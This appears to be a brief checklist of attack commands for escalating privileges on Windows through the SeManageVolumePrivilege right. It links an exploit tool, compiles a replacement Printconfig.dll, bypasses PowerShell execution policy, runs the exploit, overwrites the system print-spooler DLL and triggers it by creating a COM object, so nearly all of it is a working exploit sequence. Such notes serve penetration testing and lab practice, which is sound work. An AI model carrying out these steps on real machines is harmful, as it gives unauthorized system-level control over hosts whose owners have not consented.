SeManageVolumePrivilege-Perform volume maintenance tasks-Disabled
- [ ] `https://github.com/CsEnox/SeManageVolumeExploit`
- [ ] `x86_64-w64-mingw32-gcc Printconfig.cpp --shared -o Printconfig.dll`
- [ ] `powershell -ep bypass`
- [ ] `./SeManageVolumeExploit.exe`
- [ ] `move Printconfig.dll C:\Windows\System32\spool\drivers\x64\3\Printconfig.dll`
- [ ] execute
	```
	$type = [Type]::GetTypeFromCLSID("{854A20FB-2D44-457D-992F-EF13785D2B51}")
	$object = [Activator]::CreateInstance($type)
	```
